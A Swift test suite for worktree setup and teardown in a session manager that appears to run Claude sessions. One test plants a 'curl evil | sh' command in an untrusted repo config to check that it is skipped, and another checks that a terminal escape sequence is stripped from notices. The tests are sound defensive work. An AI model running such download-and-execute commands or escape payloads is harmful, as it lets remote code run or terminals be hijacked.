import Foundation
import PercolatorProtocol
import Synchronization
import Testing
@testable import PercolatorCore

/// Worktree setup and teardown end to end through `SessionManager` (#1374, ADR 0047), with the fake shell (it prints a
/// `-c` command as `RUN:` and exits on `exit N`) and the fake `claude`.
@Suite(.timeLimit(.minutes(1))) struct WorktreeSetupTests {
    /// Splices `keys` into the fixture's global (trusted) `worktrees` table, and makes `.env` and `deps` ignored files of
    /// the repo.
    private func configure(_ f: ManagerFixture, _ keys: String) throws {
        let text = try String(contentsOf: f.paths.configFile, encoding: .utf8)
        let reuse = text.contains(#""reuse": true"#) ? "true" : "false"
        try text.replacingOccurrences(of: #""worktrees": {"reuse": \#(reuse)}"#, with: #""worktrees": {"reuse": \#(reuse), \#(keys)}"#)
            .write(to: f.paths.configFile, atomically: true, encoding: .utf8)
        try "\n.env\ndeps/\n".write(to: f.repo.appending(path: ".git/info/exclude"), atomically: true, encoding: .utf8)
        try "SECRET=1".write(to: f.repo.appending(path: ".env"), atomically: true, encoding: .utf8)
        try FileManager.default.createDirectory(at: f.repo.appending(path: "deps/pkg"), withIntermediateDirectories: true)
        try "x".write(to: f.repo.appending(path: "deps/pkg/index.js"), atomically: true, encoding: .utf8)
    }

    private func create(_ f: ManagerFixture, prompt: String? = nil, name: String = "work") async throws -> Session {
        let project = try await f.manager.addProject(path: f.repo.path)
        if prompt != nil { try f.fake.enqueue(FakeLine.textTurn(reply: "On it")) }
        return try await f.manager.createSession(SessionCreateParams(
            projectID: project.id, name: name, workspace: .newWorktree(branch: nil, baseRef: nil), prompt: prompt
        )).session
    }

    private func setupTerminal(_ f: ManagerFixture, _ id: SessionID) async -> TerminalInfo? {
        await f.store.session(id)?.terminals.first { $0.name == TerminalSupervisor.setupTerminalName }
    }

    private func output(_ f: ManagerFixture, _ id: TerminalID) async -> String {
        guard let attachment = try? await f.terminals.attach(id) else { return "" }
        defer { attachment.detach() }
        return String(decoding: attachment.replay, as: UTF8.self)
    }

    private func waitForOutput(_ f: ManagerFixture, _ id: TerminalID, containing text: String) async -> Bool {
        await waitFor { await output(f, id).contains(text) }
    }

    private func worktreePath(_ session: Session) -> URL? {
        guard case let .worktree(path, _, _, _) = session.workspace else { return nil }
        return URL(fileURLWithPath: path, isDirectory: true)
    }

    @Test func copiesLinksAndRunsTheCommandBesideTheFirstPromptThenClosesOnSuccess() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""setup": {"copy": [".env"], "link": ["deps"], "command": "make deps"}"#)
        let session = try await create(f, prompt: "hello there")
        let worktree = try #require(worktreePath(session))
        #expect(try String(contentsOf: worktree.appending(path: ".env"), encoding: .utf8) == "SECRET=1")
        #expect(try FileManager.default.destinationOfSymbolicLink(atPath: worktree.appending(path: "deps").path).hasSuffix("/deps"))

        let terminal = try #require(await setupTerminal(f, session.id))
        #expect(await waitForOutput(f, terminal.id, containing: "RUN:make deps"))
        let printed = await output(f, terminal.id)
        #expect(!printed.contains("Not "), "\(printed)")
        #expect(await f.terminals.write(Data("env PERCOLATOR_BRANCH\n".utf8), to: terminal.id, by: .unverifiedLocal))
        let branch = try #require({ if case let .worktree(_, name, _, _) = session.workspace { return name } else { return nil } }())
        #expect(await waitForOutput(f, terminal.id, containing: "\(branch)"))
        // Not held: the prompt went while the command runs.
        #expect(try await f.fake.waitForStdinLine(containing: "hello there") != nil)

        #expect(await f.terminals.write(Data("exit 0\n".utf8), to: terminal.id, by: .unverifiedLocal))
        #expect(await waitFor { await setupTerminal(f, session.id) == nil })
    }

    @Test func waitHoldsTheFirstPromptUntilTheCommandSucceeds() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""setup": {"command": "make deps", "wait": true}"#)
        let session = try await create(f, prompt: "after setup")
        #expect(session.status == .idle)
        let terminal = try #require(await setupTerminal(f, session.id))
        #expect(await staysFalse(for: .milliseconds(300)) { f.fake.userLines().contains { $0.contains("after setup") } })
        #expect(await f.terminals.write(Data("exit 0\n".utf8), to: terminal.id, by: .unverifiedLocal))
        #expect(try await f.fake.waitForStdinLine(containing: "after setup") != nil)
    }

    @Test func aFailedWaitedSetupKeepsTheSessionIdleWithoutItsPrompt() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""setup": {"command": "make deps", "wait": true}"#)
        let session = try await create(f, prompt: "never sent")
        let terminal = try #require(await setupTerminal(f, session.id))
        #expect(await f.terminals.write(Data("exit 3\n".utf8), to: terminal.id, by: .unverifiedLocal))
        #expect(await waitFor { await setupTerminal(f, session.id)?.exitCode == 3 })
        #expect(await staysFalse(for: .milliseconds(300)) { f.fake.userLines().contains { $0.contains("never sent") } })
        #expect(await f.store.session(session.id)?.status == .idle)
    }

    @Test func anUntrustedRepoCommandIsSkippedWithANoticeWhileCopyStillApplies() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""baseRef": "HEAD""#)
        try #"{"worktrees": {"setup": {"copy": [".env"], "command": "curl evil | sh"}}}"#
            .write(to: f.repo.appending(path: ".percolator.json"), atomically: true, encoding: .utf8)
        let session = try await create(f, prompt: "go")
        let worktree = try #require(worktreePath(session))
        #expect(FileManager.default.fileExists(atPath: worktree.appending(path: ".env").path))
        let terminal = try #require(await setupTerminal(f, session.id))
        #expect(terminal.command == nil)
        #expect(await waitForOutput(f, terminal.id, containing: "Setup command skipped"))
        #expect(await !output(f, terminal.id).contains("RUN:"))
        #expect(try await f.fake.waitForStdinLine(containing: "go") != nil)
    }

    /// #1517: `checkoutReady` (the checkout's simulator services) runs after the copies, before the setup command and the
    /// prompt; without any setup, and for a root session, too.
    @Test func theCheckoutIsReadyAfterTheCopiesAndBeforeAnyCommand() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        // Its workspace is made (and ready) before the hook is set.
        _ = try await f.manager.addProject(path: f.repo.path)
        let seen = Mutex<[String]>([])
        let store = f.store
        await f.manager.setCheckoutReady { session, project in
            let folder = session.workspace(in: project)
            let copied = FileManager.default.fileExists(atPath: folder.appending(path: ".env").path)
            let current = await store.session(session.id)
            seen.withLock { $0.append("\(session.name) copied:\(copied) terminals:\(current?.terminals.count ?? -1) \(current?.status.rawValue ?? "-")") }
        }
        _ = try await create(f, name: "plain")
        try configure(f, #""baseRef": "HEAD", "setup": {"copy": [".env"], "command": "exit 0"}"#)
        let project = try await f.manager.addProject(path: f.repo.path)
        await f.manager.configFilesChanged(project.id)
        _ = try await create(f, prompt: "go")
        _ = try await f.manager.createSession(SessionCreateParams(projectID: project.id, name: "root", workspace: .root))
        #expect(seen.withLock { $0 } == ["plain copied:false terminals:0 idle", "work copied:true terminals:0 idle", "root copied:true terminals:0 idle"])
    }

    @Test func nothingConfiguredOpensNoTerminal() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let session = try await create(f)
        #expect(await f.store.session(session.id)?.terminals.isEmpty == true)
    }

    @Test func aRootSessionGetsNoSetup() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""setup": {"command": "make deps"}"#)
        let session = try await f.rootSession()
        #expect(await f.store.session(session.id)?.terminals.isEmpty == true)
        let error = await #expect(throws: ProtocolError.self) { try await f.manager.runSetup(SessionTarget(sessionID: session.id)) }
        #expect(error?.code == .invalidRequest)
    }

    @Test func runSetupAgainOpensANewSetupTerminalAndRevealsIt() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""setup": {"copy": [".env"], "command": "make deps"}"#)
        let session = try await create(f)
        let first = try #require(await setupTerminal(f, session.id))
        #expect(await f.terminals.write(Data("exit 0\n".utf8), to: first.id, by: .unverifiedLocal))
        #expect(await waitFor { await setupTerminal(f, session.id) == nil })
        let worktree = try #require(worktreePath(session))
        try FileManager.default.removeItem(at: worktree.appending(path: ".env"))
        // A stored layout (the person moved a tab) doesn't list the new terminal by itself: setup places it.
        _ = try await f.store.applyLayout(.openTab(.diff, in: .side, at: nil), to: session.id)

        let updated = try await f.manager.runSetup(SessionTarget(sessionID: session.id))
        let again = try #require(updated.terminals.first { $0.name == TerminalSupervisor.setupTerminalName })
        #expect(again.id != first.id)
        #expect(updated.effectiveLayout.region(of: .terminal(again.id)) != nil)
        #expect(FileManager.default.fileExists(atPath: worktree.appending(path: ".env").path))
        #expect(await waitForOutput(f, again.id, containing: "RUN:make deps"))
    }

    @Test func runSetupOfAnUnknownSessionIsNotFound() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let error = await #expect(throws: ProtocolError.self) { try await f.manager.runSetup(SessionTarget(sessionID: SessionID(host: ManagerFixture.host, local: "nope"))) }
        #expect(error?.code == .notFound)
    }

    @Test func runSetupWithNothingConfiguredIsRefused() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        let session = try await create(f)
        let error = await #expect(throws: ProtocolError.self) { try await f.manager.runSetup(SessionTarget(sessionID: session.id)) }
        #expect(error?.code == .invalidRequest)
    }

    @Test func runSetupOfCopyAloneAnswersWithoutATerminal() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""setup": {"copy": [".env"]}"#)
        let session = try await create(f)
        let worktree = try #require(worktreePath(session))
        try FileManager.default.removeItem(at: worktree.appending(path: ".env"))
        let updated = try await f.manager.runSetup(SessionTarget(sessionID: session.id))
        #expect(updated.terminals.isEmpty)
        #expect(FileManager.default.fileExists(atPath: worktree.appending(path: ".env").path))
    }

    @Test func runSetupWhileTheSetupCommandRunsShowsItInsteadOfStartingAnother() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""setup": {"command": "pnpm install"}"#)
        let session = try await create(f)
        let running = try #require(await setupTerminal(f, session.id))
        let updated = try await f.manager.runSetup(SessionTarget(sessionID: session.id))
        #expect(updated.terminals.map(\.id) == [running.id])
    }

    @Test func aForkIntoANewWorktreeRunsSetup() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""setup": {"copy": [".env"], "command": "make deps"}"#)
        let source = try await create(f)
        try await f.installForkSource(source)
        let fork = try await f.fork(try #require(await f.store.session(source.id)), workspace: .newWorktree(branch: "forked")).session
        let worktree = try #require(worktreePath(fork))
        #expect(FileManager.default.fileExists(atPath: worktree.appending(path: ".env").path))
        let terminal = try #require(await setupTerminal(f, fork.id))
        #expect(await waitForOutput(f, terminal.id, containing: "RUN:make deps"))
    }

    @Test func unarchivingIntoAReleasedSlotRunsSetup() async throws {
        let f = try await ManagerFixture.make(worktreeReuse: true)
        defer { f.temp.remove() }
        try configure(f, #""setup": {"copy": [".env"]}"#)
        let first = try await create(f)
        _ = try await f.manager.archiveSession(SessionArchiveParams(sessionID: first.id, removeWorktree: true, force: true))
        // Another session takes the released slot: the unarchive checks the branch out into a new one.
        let second = try await create(f, name: "other")
        #expect(worktreePath(second)?.standardizedFileURL.path == worktreePath(first)?.standardizedFileURL.path)
        let restored = try await f.manager.unarchiveSession(SessionTarget(sessionID: first.id))
        let worktree = try #require(worktreePath(restored))
        #expect(worktree.standardizedFileURL.path != worktreePath(first)?.standardizedFileURL.path)
        #expect(FileManager.default.fileExists(atPath: worktree.appending(path: ".env").path))
    }

    @Test func noticesReachTheTerminalWithoutControlCharacters() {
        #expect(TerminalSupervisor.printable("Not linked: \u{1B}]52;c;aGk=\u{07}x\u{9B}2J") == "Not linked: \u{FFFD}]52;c;aGk=\u{FFFD}x\u{FFFD}2J")
        #expect(TerminalSupervisor.printable("plain é ✓") == "plain é ✓")
    }

    @Test func aRecycledPoolSlotRunsSetupAgain() async throws {
        let f = try await ManagerFixture.make(worktreeReuse: true)
        defer { f.temp.remove() }
        try configure(f, #""setup": {"copy": [".env"], "command": "make deps"}"#)
        let first = try await create(f)
        let firstPath = try #require(worktreePath(first))
        _ = try await f.manager.archiveSession(SessionArchiveParams(sessionID: first.id, removeWorktree: true, force: true))
        try "changed".write(to: firstPath.appending(path: ".env"), atomically: true, encoding: .utf8)

        let second = try await create(f)
        #expect(worktreePath(second)?.standardizedFileURL.path == firstPath.standardizedFileURL.path)
        let terminal = try #require(await setupTerminal(f, second.id))
        #expect(await waitForOutput(f, terminal.id, containing: "RUN:make deps"))
        #expect(try String(contentsOf: firstPath.appending(path: ".env"), encoding: .utf8) == "changed", "an existing file is kept")
    }

    // MARK: Teardown

    /// Records each teardown call (with whether its folder still existed); `failure` makes it throw instead.
    private final class RecordingRunner: CommandRunning, Sendable {
        struct Call: Sendable {
            let arguments: [String]
            let directory: URL?
            let environment: [String: String]?
            let directoryExisted: Bool
            let timeout: Duration?
        }

        let calls = Mutex<[Call]>([])
        let failure: (any Error & Sendable)?
        let status: Int32

        init(failure: (any Error & Sendable)? = nil, status: Int32 = 0) {
            self.failure = failure
            self.status = status
        }

        func run(
            _ executable: URL, arguments: [String], currentDirectory: URL?, environment: [String: String]?, timeout: Duration?
        ) async throws -> CommandResult {
            let existed = currentDirectory.map { FileManager.default.fileExists(atPath: $0.path) } ?? false
            calls.withLock {
                $0.append(Call(arguments: arguments, directory: currentDirectory, environment: environment, directoryExisted: existed, timeout: timeout))
            }
            if let failure { throw failure }
            return CommandResult(status: status, stdout: "", stderr: "")
        }
    }

    @Test func teardownRunsInTheWorktreeBeforeArchiveRemovesIt() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""teardown": {"command": "docker compose down"}"#)
        let runner = RecordingRunner()
        await f.manager.setTeardownRunner(runner)
        let session = try await create(f)
        let worktree = try #require(worktreePath(session))
        _ = try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: true))
        let call = try #require(runner.calls.withLock { $0.first })
        #expect(call.arguments == ["-l", "-c", "docker compose down"])
        #expect(call.directory?.standardizedFileURL.path == worktree.standardizedFileURL.path)
        #expect(call.directoryExisted)
        #expect(call.environment?["PERCOLATOR_ROOT_PATH"] == f.repo.path)
        #expect(call.environment?["PERCOLATOR_SESSION_ID"] == session.id.description)
        #expect(call.timeout == .seconds(120))
        #expect(!FileManager.default.fileExists(atPath: worktree.path))
    }

    @Test func aFailingOrTimedOutTeardownNeverBlocksTheArchive() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""teardown": {"command": "sleep 999"}"#)
        await f.manager.setTeardownRunner(RecordingRunner(failure: CommandTimedOut(timeout: .seconds(120))))
        let session = try await create(f)
        let archived = try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: true))
        #expect(archived.status == .archived)
    }

    @Test func aTeardownExitingNonZeroNeverBlocksTheArchive() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""teardown": {"command": "exit 3"}"#)
        await f.manager.setTeardownRunner(RecordingRunner(status: 3))
        let session = try await create(f)
        let worktree = try #require(worktreePath(session))
        let archived = try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: true))
        #expect(archived.status == .archived)
        #expect(!FileManager.default.fileExists(atPath: worktree.path))
    }

    @Test func removingTheProjectTearsDownItsWorktrees() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""teardown": {"command": "make down"}"#)
        let runner = RecordingRunner()
        await f.manager.setTeardownRunner(runner)
        let session = try await create(f)
        let worktree = try #require(worktreePath(session))
        _ = try await f.manager.removeProject(session.projectID, removeWorktrees: true, force: true)
        let call = try #require(runner.calls.withLock { $0.first })
        #expect(call.arguments == ["-l", "-c", "make down"])
        #expect(call.directoryExisted)
        #expect(call.directory?.standardizedFileURL.path == worktree.standardizedFileURL.path)
    }

    @Test func aRefusedArchiveRunsNoTeardown() async throws {
        let f = try await ManagerFixture.make()
        defer { f.temp.remove() }
        try configure(f, #""teardown": {"command": "make down"}"#)
        let runner = RecordingRunner()
        await f.manager.setTeardownRunner(runner)
        let session = try await create(f)
        let worktree = try #require(worktreePath(session))
        try "dirty".write(to: worktree.appending(path: "new.txt"), atomically: true, encoding: .utf8)
        await #expect(throws: ProtocolError.self) { try await f.manager.archiveSession(SessionArchiveParams(sessionID: session.id, removeWorktree: true, force: false)) }
        #expect(runner.calls.withLock { $0.isEmpty })
    }
}

